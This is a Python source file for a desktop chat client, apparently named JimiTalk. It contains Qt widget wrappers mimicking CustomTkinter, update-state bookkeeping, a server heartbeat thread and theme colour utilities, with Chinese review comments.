        fill.setColorAt(0.0, top)
        fill.setColorAt(1.0, bottom)
        painter.fillPath(path, fill)

        border = _qt_color(self._options.get("border_color", "#DDE3EC"))
        border.setAlpha(round((96 if _QT_APPEARANCE_MODE == "dark" else 132) * (1.0 - 0.55 * focus)))
        painter.setPen(QPen(border, 1.0))
        painter.setBrush(Qt.BrushStyle.NoBrush)
        painter.drawPath(path)

        if focus > 0.001:
            # 只保留连续渐变的极光细线，不再在它下方垫整圈蓝色底线。
            ring = self._aurora_gradient(rect, self._glow_angle, round(235 * focus))
            painter.setPen(QPen(QBrush(ring), 2.45))
            painter.drawPath(path)
        painter.end()
        QLineEdit.paintEvent(self, event)


# 桌面审阅：多行文本兼容层将旧的字符串索引操作映射成 QTextEdit 操作，保留业务使用的少量读写/滚动接口。
class CTkTextbox(QTextEdit, _CompatWidget):
    def __init__(self, parent=None, **kwargs):
        kwargs.setdefault("fg_color", globals().get("COLOR_INPUT_BG", "#FFFFFF"))
        kwargs.setdefault("text_color", globals().get("COLOR_TEXT_MAIN", "#182033"))
        kwargs.setdefault("border_color", globals().get("COLOR_BORDER", "#DDE3EC"))
        super().__init__(parent)
        self._compat_init(parent, **kwargs)
        self._apply_options(kwargs)

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)
        if "state" in options:
            self.setReadOnly(options["state"] == "disabled")
            # Tk 的 disabled 文本框仍可滚动；Qt 若直接 disable 整个控件会同时
            # 禁掉滚轮和滚动条，因此这里只设为只读并保持控件可交互。
            self.setEnabled(True)
        bg = _qt_color(self._options.get("fg_color", "#FFFFFF"))
        text = _qt_color(self._options.get("text_color", "#182033"))
        border = _qt_color(self._options.get("border_color", "#FFFFFF"))
        radius = int(self._options.get("corner_radius", 18))
        self.setStyleSheet(
            f"QTextEdit {{ background-color: {bg.name(QColor.NameFormat.HexArgb)}; "
            f"color: {text.name(QColor.NameFormat.HexArgb)}; border: 1px solid {border.name(QColor.NameFormat.HexArgb)}; "
            f"border-radius: {radius}px; padding: 12px; }}"
            "QScrollBar:vertical { width: 6px; background: transparent; }"
            "QScrollBar::handle:vertical { background: rgba(120,140,180,90); border-radius: 3px; }"
        )

    def insert(self, index, text):
        cursor = self.textCursor()
        if index == "end":
            cursor.movePosition(cursor.MoveOperation.End)
        else:
            cursor.movePosition(cursor.MoveOperation.Start)
        cursor.insertText(str(text))
        self.setTextCursor(cursor)

    def delete(self, _start, _end=None):
        self.clear()

    def get(self, _start="1.0", _end="end"):
        return self.toPlainText()

    def see(self, _index):
        self.moveCursor(self.textCursor().MoveOperation.End)

    def yview_moveto(self, fraction):
        bar = self.verticalScrollBar()
        bar.setValue(round(bar.maximum() * float(fraction)))


# 桌面审阅：复选框的内部 checked 状态和 StringVar 需要同步；触发用户回调时提供的是当前选择结果。
class CTkCheckBox(QCheckBox, _CompatWidget):
    def __init__(self, parent=None, text="", variable=None, onvalue="1", offvalue="0", command=None, **kwargs):
        super().__init__(str(text), parent)
        self._compat_init(parent, text=text, **kwargs)
        self._variable = variable or StringVar(offvalue)
        self._onvalue = str(onvalue)
        self._offvalue = str(offvalue)
        self._command = command
        self.setChecked(self._variable.get() == self._onvalue)
        self.toggled.connect(self._on_toggle)
        self._apply_options(kwargs)

    def _on_toggle(self, checked):
        self._variable.set(self._onvalue if checked else self._offvalue)
        if self._command:
            self._command()

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)
        text = _qt_color(self._options.get("text_color", "#182033"))
        accent = _qt_color(self._options.get("fg_color", "#3478F6"))
        self.setStyleSheet(
            f"QCheckBox {{ color: {text.name()}; spacing: 9px; background: transparent; }}"
            "QCheckBox::indicator { width: 18px; height: 18px; border-radius: 6px; border: 1px solid rgba(255,255,255,140); }"
            f"QCheckBox::indicator:checked {{ background: {accent.name()}; }}"
        )

    def get(self):
        return self._variable.get()


class ShareTargetCheckBox(CTkCheckBox):
    """分享对象专用高对比勾选框，在浅色磨砂背景上保持清晰。"""
    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self.setMinimumHeight(34)
        self.setMouseTracking(True)

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        painter.setRenderHint(QPainter.RenderHint.TextAntialiasing, True)
        painter.setOpacity(1.0 if self.isEnabled() else 0.46)
        box_size = 22.0
        box = QRectF(2.0, (self.height() - box_size) / 2.0, box_size, box_size)
        accent = _qt_color(self._options.get("fg_color", "#3478F6"))
        text_color = _qt_color(self._options.get("text_color", COLOR_TEXT_MAIN))

        if self.isChecked():
            painter.setPen(QPen(accent.darker(108), 1.6))
            painter.setBrush(accent)
        else:
            border = _qt_color(self._options.get("border_color", "#8FA2BD"))
            border.setAlpha(235 if self.underMouse() else 205)
            fill = QColor(255, 255, 255, 125 if self.underMouse() else 88)
            painter.setPen(QPen(border, 1.7))
            painter.setBrush(fill)
        painter.drawRoundedRect(box, 6.0, 6.0)

        if self.isChecked():
            tick = QPainterPath()
            tick.moveTo(box.left() + 5.0, box.center().y())
            tick.lineTo(box.left() + 9.2, box.bottom() - 5.2)
            tick.lineTo(box.right() - 4.2, box.top() + 5.2)
            tick_pen = QPen(QColor(255, 255, 255, 255), 2.5)
            tick_pen.setCapStyle(Qt.PenCapStyle.RoundCap)
            tick_pen.setJoinStyle(Qt.PenJoinStyle.RoundJoin)
            painter.setPen(tick_pen)
            painter.setBrush(Qt.BrushStyle.NoBrush)
            painter.drawPath(tick)

        painter.setPen(text_color)
        painter.setFont(self.font())
        painter.drawText(
            QRectF(36.0, 0.0, max(1.0, self.width() - 38.0), float(self.height())),
            Qt.AlignmentFlag.AlignLeft | Qt.AlignmentFlag.AlignVCenter,
            self.text())


# 桌面审阅：开关以 Qt checked 为事实状态，滑块位置只是过渡动画；不能用动画进度推断业务开关是否启用。
class CTkSwitch(CTkCheckBox):
    """磨砂界面专用胶囊开关，替代几乎不可见的系统复选框指示器。"""
    def __init__(self, parent=None, **kwargs):
        self._thumb_position = 0.0
        self._thumb_animation = None
        super().__init__(parent, **kwargs)
        self._thumb_position = 1.0 if self.isChecked() else 0.0
        switch_width = max(50, int(kwargs.get("width", 54)))
        self.setFixedSize(switch_width, 30)
        self.setCursor(Qt.CursorShape.PointingHandCursor)
        self.setFocusPolicy(Qt.FocusPolicy.StrongFocus)
        self.toggled.connect(self._animate_thumb)

    def hitButton(self, position):
        """让可见的整个胶囊都参与命中，避免开启后右侧滑块无法点回关闭。"""
        return self.rect().contains(position)

    def getThumbPosition(self):
        return self._thumb_position

    def setThumbPosition(self, value):
        self._thumb_position = max(-0.05, min(1.05, float(value)))
        self.update()

    thumbPosition = Property(float, getThumbPosition, setThumbPosition)

    def _animate_thumb(self, checked):
        if self._thumb_animation is not None:
            self._thumb_animation.stop()
            self._thumb_animation.deleteLater()
        animation = QPropertyAnimation(self, b"thumbPosition", self)
        animation.setDuration(230)
        animation.setStartValue(self._thumb_position)
        animation.setEndValue(1.0 if checked else 0.0)
        spring = QEasingCurve(QEasingCurve.Type.OutBack)
        spring.setOvershoot(0.42)
        animation.setEasingCurve(spring)
        self._thumb_animation = animation

        def release_animation():
            if self._thumb_animation is animation:
                self._thumb_animation = None
            animation.deleteLater()

        animation.finished.connect(release_animation)
        animation.start()

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        painter.setOpacity(1.0 if self.isEnabled() else 0.45)
        track = QRectF(1.5, 2.5, self.width() - 3.0, self.height() - 5.0)
        progress = max(0.0, min(1.0, self._thumb_position))
        accent = _qt_color(self._options.get("progress_color", "#3478F6"))
        off = QColor("#CBD5E1" if _QT_APPEARANCE_MODE != "dark" else "#3B4553")
        fill = QColor(
            round(off.red() + (accent.red() - off.red()) * progress),
            round(off.green() + (accent.green() - off.green()) * progress),
            round(off.blue() + (accent.blue() - off.blue()) * progress),
            245)
        border = QColor("#AAB8CB" if _QT_APPEARANCE_MODE != "dark" else "#667386")
        painter.setPen(QPen(border, 1.0))
        painter.setBrush(fill)
        painter.drawRoundedRect(track, track.height() / 2.0, track.height() / 2.0)

        radius = 10.0
        left_x = track.left() + track.height() / 2.0
        right_x = track.right() - track.height() / 2.0
        center_x = left_x + (right_x - left_x) * self._thumb_position
        center_y = track.center().y()
        painter.setPen(Qt.PenStyle.NoPen)
        painter.setBrush(QColor(20, 30, 45, 38))
        painter.drawEllipse(QPointF(center_x, center_y + 1.5), radius + 0.6, radius + 0.6)
        painter.setBrush(QColor(255, 255, 255, 255))
        painter.drawEllipse(QPointF(center_x, center_y), radius, radius)

        if self.hasFocus():
            focus = QColor(accent)
            focus.setAlpha(105)
            painter.setPen(QPen(focus, 2.0))
            painter.setBrush(Qt.BrushStyle.NoBrush)
            painter.drawRoundedRect(track.adjusted(-0.5, -0.5, 0.5, 0.5),
                                    track.height() / 2.0, track.height() / 2.0)


class CTkProgressBar(QProgressBar, _CompatWidget):
    def __init__(self, parent=None, mode="determinate", **kwargs):
        super().__init__(parent)
        self._compat_init(parent, mode=mode, **kwargs)
        self._mode = mode
        self.setTextVisible(False)
        self.setRange(0, 0 if mode == "indeterminate" else 1000)
        self._apply_options(kwargs)

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)
        bg = _qt_color(self._options.get("fg_color", "#DCE5F2"))
        accent = _qt_color(self._options.get("progress_color", "#3478F6"))
        self.setStyleSheet(
            f"QProgressBar {{ background: {bg.name()}; border: none; border-radius: 3px; }}"
            f"QProgressBar::chunk {{ background: {accent.name()}; border-radius: 3px; }}"
        )

    def start(self):
        self.setRange(0, 0)

    def stop(self):
        if self._mode == "indeterminate":
            self.setRange(0, 1000)

    def set(self, value):
        self.setRange(0, 1000)
        self.setValue(round(float(value) * 1000))


# 桌面审阅：思考进度条通过本地定时器重绘，不代表网络请求进度；隐藏或停止时必须停表。
class AuroraThinkingBar(CTkProgressBar):
    """与极光搜索框同系的居中流光思考条。"""

    def __init__(self, parent=None, **kwargs):
        self._thinking_phase = 0.0
        self._thinking_timer = None
        kwargs.setdefault("width", 524)
        kwargs.setdefault("height", 26)
        kwargs.setdefault("fg_color", globals().get("COLOR_INPUT_BG", "#FFFFFF"))
        kwargs.setdefault("progress_color", globals().get("COLOR_BLUE_BTN", "#3478F6"))
        super().__init__(parent, mode="indeterminate", **kwargs)
        self._thinking_timer = QTimer(self)
        self._thinking_timer.setInterval(16)
        self._thinking_timer.timeout.connect(self._advance_thinking_glow)
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)
        self.update()

    def _advance_thinking_glow(self):
        self._thinking_phase = (self._thinking_phase + 0.0085) % 1.0
        self.update()

    def start(self):
        self._thinking_phase = 0.0
        if self._thinking_timer is not None and not self._thinking_timer.isActive():
            self._thinking_timer.start()
        self.update()

    def stop(self):
        if self._thinking_timer is not None:
            self._thinking_timer.stop()
        self.update()

    def hideEvent(self, event):
        self.stop()
        QProgressBar.hideEvent(self, event)

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        track = QRectF(self.rect()).adjusted(2.0, 5.0, -2.0, -5.0)
        radius = min(8.0, track.height() / 2.0)
        path = QPainterPath()
        path.addRoundedRect(track, radius, radius)

        surface = _qt_color(self._options.get("fg_color", globals().get("COLOR_INPUT_BG", "#FFFFFF")))
        surface.setAlpha(218 if _QT_APPEARANCE_MODE == "dark" else 232)
        painter.fillPath(path, surface)
        border = _qt_color(globals().get("COLOR_BORDER", "#DDE3EC"))
        border.setAlpha(118 if _QT_APPEARANCE_MODE == "dark" else 150)
        painter.setPen(QPen(border, 1.0))
        painter.setBrush(Qt.BrushStyle.NoBrush)
        painter.drawPath(path)

        span = max(150.0, track.width() * 0.38)
        glow_left = track.left() - span + self._thinking_phase * (track.width() + span * 2.0)
        glow = QLinearGradient(glow_left, 0.0, glow_left + span, 0.0)
        stops = (
            (0.00, "#3B82F6", 0),
            (0.16, "#3B82F6", 74),
            (0.38, "#22D3EE", 185),
            (0.52, "#E0F2FE", 245),
            (0.68, "#C4B5FD", 205),
            (0.84, "#F9A8D4", 96),
            (1.00, "#F9A8D4", 0),
        )
        for position, value, alpha in stops:
            color = QColor(value)
            color.setAlpha(alpha)
            glow.setColorAt(position, color)
        painter.save()
        painter.setClipPath(path)
        painter.fillRect(QRectF(glow_left, track.top() - 4.0, span, track.height() + 8.0), glow)
        highlight = QLinearGradient(track.left(), track.top(), track.left(), track.bottom())
        highlight.setColorAt(0.0, QColor(255, 255, 255, 92))
        highlight.setColorAt(0.48, QColor(255, 255, 255, 12))
        highlight.setColorAt(1.0, QColor(255, 255, 255, 0))
        painter.fillPath(path, highlight)
        painter.restore()


# 桌面审阅：滚动容器的布局目标是内部 _content；旧代码看到的逻辑孩子和 QScrollArea 的 viewport 并非同一层。
class CTkScrollableFrame(QScrollArea, _CompatWidget):
    def __init__(self, parent=None, **kwargs):
        super().__init__(parent)
        self._compat_init(parent, **kwargs)
        self.setWidgetResizable(True)
        self.setFrameShape(QScrollArea.Shape.NoFrame)
        self._content = QWidget()
        self._content.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)
        self.setWidget(self._content)
        self._parent_canvas = self
        self.setStyleSheet(
            "QScrollArea { background: transparent; border: none; }"
            "QScrollArea > QWidget > QWidget { background: transparent; }"
            "QScrollBar:vertical { width: 6px; background: transparent; }"
            "QScrollBar::handle:vertical { background: rgba(120,140,180,90); border-radius: 3px; min-height: 26px; }"
        )
        self._apply_options(kwargs)

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)

    def yview_moveto(self, fraction):
        bar = self.verticalScrollBar()
        bar.setValue(round(bar.maximum() * float(fraction)))

    def yview(self):
        bar = self.verticalScrollBar()
        span = max(1, bar.maximum() - bar.minimum())
        first = (bar.value() - bar.minimum()) / span
        page = bar.pageStep() / max(span + bar.pageStep(), 1)
        return first, min(1.0, first + page)


class CTkImage:
    def __init__(self, light_image=None, dark_image=None, size=None):
        self._pil = dark_image if _QT_APPEARANCE_MODE == "dark" and dark_image is not None else light_image
        self._size = size

    # 桌面审阅：QImage.copy 切断与局部 Python bytes 的缓冲区依赖，再生成 QPixmap；缩略图尺寸只影响显示。
    def pixmap(self):
        if self._pil is None:
            return QPixmap()
        image = self._pil.convert("RGBA")
        data = image.tobytes("raw", "RGBA")
        qimage = QImage(data, image.width, image.height, QImage.Format.Format_RGBA8888).copy()
        pixmap = QPixmap.fromImage(qimage)
        if self._size:
            pixmap = pixmap.scaled(int(self._size[0]), int(self._size[1]),
                                   Qt.AspectRatioMode.KeepAspectRatio,
                                   Qt.TransformationMode.SmoothTransformation)
        return pixmap


class LiquidStatusIsland(CTkLabel):
    """仅在断线时显示的固定红点，不拦截鼠标。"""
    def __init__(self, parent=None, **kwargs):
        super().__init__(parent, **kwargs)
        self._collapsed = QRect(0, 0, 12, 12)
        self._expanded = False
        self.setText("")
        self.setFixedSize(12, 12)
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents, True)
        self.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.setStyleSheet(
            "background: transparent; border: none; padding: 0;"
        )

    def _apply_options(self, options):
        CTkLabel._apply_options(self, options)
        self.setText("")
        self.setStyleSheet(
            "background: transparent; border: none; padding: 0;"
        )

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        painter.setPen(QPen(QColor(255, 255, 255, 190), 1))
        painter.setBrush(QColor(239, 68, 68, 245))
        painter.drawEllipse(QRectF(self.rect()).adjusted(1, 1, -1, -1))

    def _toggle(self, expanded):
        self._expanded = False
        self.setFixedSize(12, 12)

    def enterEvent(self, event):
        super().enterEvent(event)

    def leaveEvent(self, event):
        super().leaveEvent(event)

    def mousePressEvent(self, event):
        super().mousePressEvent(event)


# PySide QWidget 也提供名为 destroy 的底层窗口方法。显式绑定兼容销毁逻辑，
# 确保原界面代码销毁卡片时，整棵控件树真正隐藏并延迟释放。
for _compat_class in (CTkFrame, CTkLabel, CTkButton, CTkEntry, CTkTextbox,
                      CTkCheckBox, CTkSwitch, CTkProgressBar, CTkScrollableFrame,
                      LiquidStatusIsland):
    _compat_class.destroy = _CompatWidget.destroy


def set_appearance_mode(mode):
    global _QT_APPEARANCE_MODE
    _QT_APPEARANCE_MODE = "dark" if str(mode).lower() == "dark" else "light"
    root_widget = globals().get("root")
    if root_widget is not None:
        enable_windows_acrylic(root_widget)
        root_widget.update()


# 桌面审阅：此名称是本文件的兼容命名空间，不是导入的 CustomTkinter 库；下面业务代码实际创建的都是 Qt 控件。
customtkinter = SimpleNamespace(
    CTk=CTk,
    CTkFrame=CTkFrame,
    CTkLabel=CTkLabel,
    CTkButton=CTkButton,
    CTkEntry=CTkEntry,
    CTkTextbox=CTkTextbox,
    CTkCheckBox=CTkCheckBox,
    CTkSwitch=CTkSwitch,
    CTkProgressBar=CTkProgressBar,
    CTkScrollableFrame=CTkScrollableFrame,
    CTkImage=CTkImage,
    set_appearance_mode=set_appearance_mode,
)

# 兼容旧动画层的名称；页面切换会在下方改为原生 Qt 动画。
Label = CTkLabel

# =====================================================================
# 【0. 防网络劫持魔法与全局配置】
# =====================================================================
# 桌面审阅：启动时清空进程级 HTTP(S) 代理配置，会影响本进程后续所有 requests/SDK 请求；这是现有桌面连接策略。
os.environ["HTTP_PROXY"] = ""
os.environ["HTTPS_PROXY"] = ""
os.environ["http_proxy"] = ""
os.environ["https_proxy"] = ""

if getattr(sys, "frozen", False):
    APP_DIR = os.path.dirname(os.path.abspath(sys.executable))
else:
    APP_DIR = os.path.dirname(os.path.abspath(__file__))


# 桌面审阅：按用户目录、临时目录探测可写位置；这里只验证写权限，不提供账号间数据隔离或凭据加密。
def _resolve_user_data_dir():
    """配置与记录必须位于普通用户可写目录，不能依赖 EXE 安装目录权限。"""
    candidates = [
        os.path.join(os.environ.get("LOCALAPPDATA", ""), "JimiTalk"),
        os.path.join(os.environ.get("APPDATA", ""), "JimiTalk"),
        os.path.join(tempfile.gettempdir(), "JimiTalk"),
    ]
    for folder in candidates:
        if not folder:
            continue
        try:
            os.makedirs(folder, exist_ok=True)
            probe = os.path.join(folder, f".write_test_{os.getpid()}")
            with open(probe, "wb") as probe_file:
                probe_file.write(b"ok")
            os.remove(probe)
            return folder
        except OSError:
            continue
    return APP_DIR


USER_DATA_DIR = _resolve_user_data_dir()
UPDATE_STATE_FILE = os.path.join(USER_DATA_DIR, "jimitalk_update_state.json")
LEGACY_VERSION_FILE = os.path.join(USER_DATA_DIR, "jimitalk_version.json")
PENDING_UPDATE_FILE = os.path.join(USER_DATA_DIR, ".jimitalk_update_pending.json")


# 桌面审阅：迁移只在目标文件不存在时复制旧文件，既不删除旧副本，也不覆盖已经迁移的用户数据。
def _migrate_legacy_user_file(filename, target_path):
    """首次使用新版时保留原目录中的主题和历史数据。"""
    if os.path.exists(target_path):
        return
    for legacy_path in dict.fromkeys((os.path.join(APP_DIR, filename), os.path.abspath(filename))):
        if os.path.abspath(legacy_path) == os.path.abspath(target_path) or not os.path.isfile(legacy_path):
            continue
        try:
            shutil.copy2(legacy_path, target_path)
            return
        except OSError:
            continue

# =====================================================================
# 【发布版本号——以后打包新版本时，只需要修改下面这一行】
# =====================================================================
BUILTIN_APP_VERSION = "3.0.0"


# 软件版本只由当前代码/安装包决定。服务端填写的版本文本只用于更新界面展示，
# 绝不能覆盖这里的值。
APP_VERSION = BUILTIN_APP_VERSION


# 桌面审阅：发布编号与展示版本独立读取；本地 APP_VERSION 仍由内置版本决定，不能由服务端展示文本提升。
def _read_update_state():
    """读取独立于账号的发布编号，并兼容旧更新器留下的展示版本。"""
    release_id = ""
    display_version = ""
    try:
        with open(UPDATE_STATE_FILE, "r", encoding="utf-8") as f:
            state = json.load(f)
        release_id = str(state.get("installed_release_id", "") or "")
        display_version = str(state.get("installed_display_version", "") or "")
    except Exception:
        pass
    if not display_version:
        try:
            with open(LEGACY_VERSION_FILE, "r", encoding="utf-8") as f:
                display_version = str(json.load(f).get("version", "") or "")
        except Exception:
            pass
    return release_id, display_version


# 桌面审阅：临时文件 flush/fsync 后 replace 减少半写状态；固定 .tmp 名称未覆盖多进程并发写入场景。
def _write_update_state(release_id, display_version=""):
    """原子保存已处理批次；展示版本只用于旧状态迁移，不参与 APP_VERSION。"""
    state_temp_path = UPDATE_STATE_FILE + ".tmp"
    with open(state_temp_path, "w", encoding="utf-8") as f:
        json.dump(
            {
                "installed_release_id": str(release_id or ""),
                "installed_display_version": str(display_version or ""),
            },
            f,
            ensure_ascii=False,
            indent=2,
        )
        f.flush()
        os.fsync(f.fileno())
    os.replace(state_temp_path, UPDATE_STATE_FILE)


INSTALLED_RELEASE_ID, INSTALLED_DISPLAY_VERSION = _read_update_state()


# 桌面审阅：启动确认只发生在事件循环已启动以后；成功记录批次才清理 pending 和旧 EXE 备份，不等于所有业务健康检查通过。
def finalize_successful_update():
    """新版界面成功启动后确认发布编号，并清理旧 EXE 备份。"""
    global INSTALLED_RELEASE_ID, INSTALLED_DISPLAY_VERSION
    if not os.path.exists(PENDING_UPDATE_FILE):
        return
    try:
        with open(PENDING_UPDATE_FILE, "r", encoding="utf-8") as f:
            pending = json.load(f)
        confirmed_release_id = str(pending.get("release_id", ""))
        confirmed_display_version = str(
            pending.get("display_version", pending.get("version", "")) or ""
        )
        _write_update_state(confirmed_release_id, confirmed_display_version)
        INSTALLED_RELEASE_ID = confirmed_release_id
        INSTALLED_DISPLAY_VERSION = confirmed_display_version
        os.remove(PENDING_UPDATE_FILE)
        if getattr(sys, "frozen", False):
            backup_path = os.path.abspath(sys.executable) + ".bak"
            if os.path.exists(backup_path):
                os.remove(backup_path)
    except Exception:
        pass

# Ordinary desktop features use the same verified HTTPS origin as the phone.
DESKTOP_API_URL = (os.environ.get("JIMITALK_SERVER_URL", "").strip().rstrip("/") or DIRECT_SERVER_URL)
# The legacy background service has a separate, fixed origin.
SERVER_URL = LEGACY_SERVER_URL

CURRENT_PHONE = ""
CURRENT_NICKNAME = ""
DESKTOP_SESSION = object()
DESKTOP_LOGIN = {}
DESKTOP_FLAGS = normalize_flags(None)
desktop_personalization = None
desktop_feature_widgets = []
SERVER_ONLINE = False
CONFIG_FILE = os.path.join(USER_DATA_DIR, "jimitalk_config.json")
desktop_login_store = DesktopLoginStore(CONFIG_FILE, (
    os.path.join(APP_DIR, "jimitalk_config.json"), os.path.abspath("jimitalk_config.json"),
))
HEARTBEAT_INTERVAL = 3
APP_STOP_EVENT = threading.Event()


# =====================================================================
# 【1. 心跳线程：极致保活机制】
# =====================================================================
# 桌面审阅：心跳线程用停止事件等待，登录后通过通讯录读取刷新活跃时间；窗口隐藏到托盘不会暂停心跳。
def ping_server():
    global SERVER_ONLINE
    session = requests.Session()
    session.headers.update({'Connection': 'keep-alive'})
    while not APP_STOP_EVENT.is_set():
        try:
            phone = CURRENT_PHONE
            if phone:
                # 当前服务端的 /api/ping 只检查服务是否存活，并不会刷新用户在线时间。
                # /api/get_friends 是无副作用的读取接口，同时会调用 mark_active(phone)，
                # 因而可作为登录后的在线心跳，在窗口隐藏到托盘时也会持续运行。
                res = session.post(
                    f"{DESKTOP_API_URL}/api/get_friends",
                    json={"phone": phone},
                    allow_redirects=False,
                    timeout=5
                )
            else:
                res = session.get(
                    f"{DESKTOP_API_URL}/api/ping",
                    params={"_t": int(time.time() * 1000)},
                    allow_redirects=False,
                    timeout=5
                )
            payload = res.json() if res.status_code == 200 else None
            SERVER_ONLINE = isinstance(payload, dict) and payload.get("status") == ("success" if phone else "ok")
        except (requests.RequestException, ValueError):
            SERVER_ONLINE = False
        try:
            root.after(0, update_server_status_ui)
        except:
            pass
        APP_STOP_EVENT.wait(HEARTBEAT_INTERVAL)


# 桌面审阅：此线程在根窗口创建前便启动；早到的 UI 通知由心跳内部容错处理，导入该文件会产生真实网络副作用。
threading.Thread(target=ping_server, daemon=True).start()

# =====================================================================
# 【2. 智谱 AI 与 桌面级专业 UI 规范】
# =====================================================================
THEME_FILE = os.path.join(USER_DATA_DIR, "jimitalk_theme.json")
_migrate_legacy_user_file("jimitalk_theme.json", THEME_FILE)


def _read_theme_settings():
    try:
        with open(THEME_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            return data if isinstance(data, dict) else {}
    except Exception:
        return {}


_THEME_SETTINGS = _read_theme_settings()
APPEARANCE_MODE = "dark" if _THEME_SETTINGS.get("appearance") == "dark" else "light"
DESKTOP_EDITION = "oxygen" if _THEME_SETTINGS.get("edition") == "oxygen" else "hydrogen"
DESKTOP_STYLES = {"legacy": "经典", "new": "简约", "millennium": "千禧年", "liquid": "液态玻璃"}
DESKTOP_STYLE = _THEME_SETTINGS.get("desktop_style", "liquid")
if not isinstance(DESKTOP_STYLE, str) or DESKTOP_STYLE not in DESKTOP_STYLES:
    DESKTOP_STYLE = "liquid"
customtkinter.set_appearance_mode(APPEARANCE_MODE)

FONT_MAIN = ("Microsoft YaHei", 14)
FONT_TITLE = ("Microsoft YaHei", 24, "bold")
FONT_SUB = ("Microsoft YaHei", 12)
FONT_BTN = ("Microsoft YaHei", 14, "bold")

LIGHT_UI = {
    "bg": "#EEF4FC", "card": "#FCFDFF", "input": "#F8FAFF", "text": "#182131",
    "subtext": "#566477", "border": "#D2DEED", "hover": "#E8F1FC",
    "muted": "#EDF2FE", "active": "#DDEBFF", "avatar": "#E1ECFA"
}
DARK_UI = {
    "bg": "#0E1116", "card": "#181C23", "input": "#20252E", "text": "#F5F7FA",
    "subtext": "#AAB2C0", "border": "#2A303A", "hover": "#242A34",
    "muted": "#202630", "active": "#1C2C43", "avatar": "#2A313C"
}


def _ui_palette(mode=None):
    return DARK_UI if (mode or APPEARANCE_MODE) == "dark" else LIGHT_UI


_INITIAL_UI = _ui_palette()
COLOR_BG_BASE = _INITIAL_UI["bg"]
COLOR_CARD_GLASS = _INITIAL_UI["card"]
COLOR_INPUT_BG = _INITIAL_UI["input"]
COLOR_TEXT_MAIN = _INITIAL_UI["text"]
COLOR_TEXT_SUB = _INITIAL_UI["subtext"]
COLOR_BORDER = _INITIAL_UI["border"]
COLOR_HOVER_SURFACE = _INITIAL_UI["hover"]
COLOR_MUTED_SURFACE = _INITIAL_UI["muted"]
COLOR_ACTIVE_NAV_BG = _INITIAL_UI["active"]
COLOR_AVATAR_BG = _INITIAL_UI["avatar"]
COLOR_DANGER_HOVER = ("#FEE2E2", "#4A252A")


def _validated_hex_color(value):
    """接受 #2563EB、2563EB、＃2563EB、0x2563EB 和三位缩写。"""
    value = str(value).strip().upper().replace("＃", "#")
    if value.startswith("0X"):
        value = value[2:]
    if value.startswith("#"):
        value = value[1:]
    if re.fullmatch(r"[0-9A-F]{3}", value):
        value = "".join(channel * 2 for channel in value)
    return f"#{value}" if re.fullmatch(r"[0-9A-F]{6}", value) else None


def _normalize_hex_color(value, fallback="#2563EB"):
    return _validated_hex_color(value) or fallback


def _accessible_accent(value):
    """深色模式禁止近黑交互色，自动抬高过暗颜色的亮度。"""
    value = _normalize_hex_color(value)
    channels = [int(value[i:i + 2], 16) for i in (1, 3, 5)]
    luminance = 0.2126 * channels[0] + 0.7152 * channels[1] + 0.0722 * channels[2]
    if APPEARANCE_MODE != "dark" or luminance >= 55:
        return value
    red, green, blue = (channel / 255 for channel in channels)
    hue, lightness, saturation = colorsys.rgb_to_hls(red, green, blue)
    red, green, blue = colorsys.hls_to_rgb(hue, max(lightness, 0.48), max(saturation, 0.28))
    return f"#{round(red * 255):02X}{round(green * 255):02X}{round(blue * 255):02X}"


def _hover_color(value):
    value = _normalize_hex_color(value)
    red, green, blue = (int(value[i:i + 2], 16) / 255 for i in (1, 3, 5))
    hue, lightness, saturation = colorsys.rgb_to_hls(red, green, blue)
    red, green, blue = colorsys.hls_to_rgb(hue, max(0.15, lightness * 0.78), saturation)
    return f"#{round(red * 255):02X}{round(green * 255):02X}{round(blue * 255):02X}"


def _soft_theme_tint(value):
    value = _normalize_hex_color(value)
    channels = [int(value[i:i + 2], 16) for i in (1, 3, 5)]
    base_color = DARK_UI["muted"] if APPEARANCE_MODE == "dark" else "#FFFFFF"
    base = [int(base_color[i:i + 2], 16) for i in (1, 3, 5)]
    weight = 0.36 if APPEARANCE_MODE == "dark" else 0.18
    mixed = [round(channel * weight + background * (1 - weight))
             for channel, background in zip(channels, base)]
    return f"#{mixed[0]:02X}{mixed[1]:02X}{mixed[2]:02X}"


BASE_THEME_COLOR = _normalize_hex_color(_THEME_SETTINGS.get("primary"), "#2563EB")


def _load_theme_color():
    return _accessible_accent(BASE_THEME_COLOR)


def _load_notice_color():
    return _normalize_hex_color(_THEME_SETTINGS.get("notice"), "#EF4444")


COLOR_BLUE_BTN = _load_theme_color()
COLOR_BLUE_HOVER = _hover_color(COLOR_BLUE_BTN)
COLOR_NOTICE_BADGE = _load_notice_color()
COLOR_WHITE = "#FFFFFF"
palette_swatch_buttons = []
notice_palette_swatch_buttons = []
PENDING_THEME_COLOR = COLOR_BLUE_BTN
PENDING_NOTICE_COLOR = COLOR_NOTICE_BADGE

CURRENT_AVATAR = ""
active_chat_type = "friend"
active_group_info = None
media_picker_callback = None
share_pending_record = None
# 桌面审阅：头像原图、显示包装与群详情都是进程内强引用缓存；当前没有容量/存活期预算，需与退出账号清理分别审视。
remote_image_cache = {}
remote_image_refs = []
contact_cache = {"friends": [], "groups": []}
group_detail_cache = {}
group_detail_loading = set()
contact_poll_started = False
chat_poll_started = False
background_workers_started = False
main_app_ready = False
contact_badge_hosts = {}
contact_structure_signature = ""
chat_send_lock = threading.Lock()
contact_refresh_lock = threading.Lock()


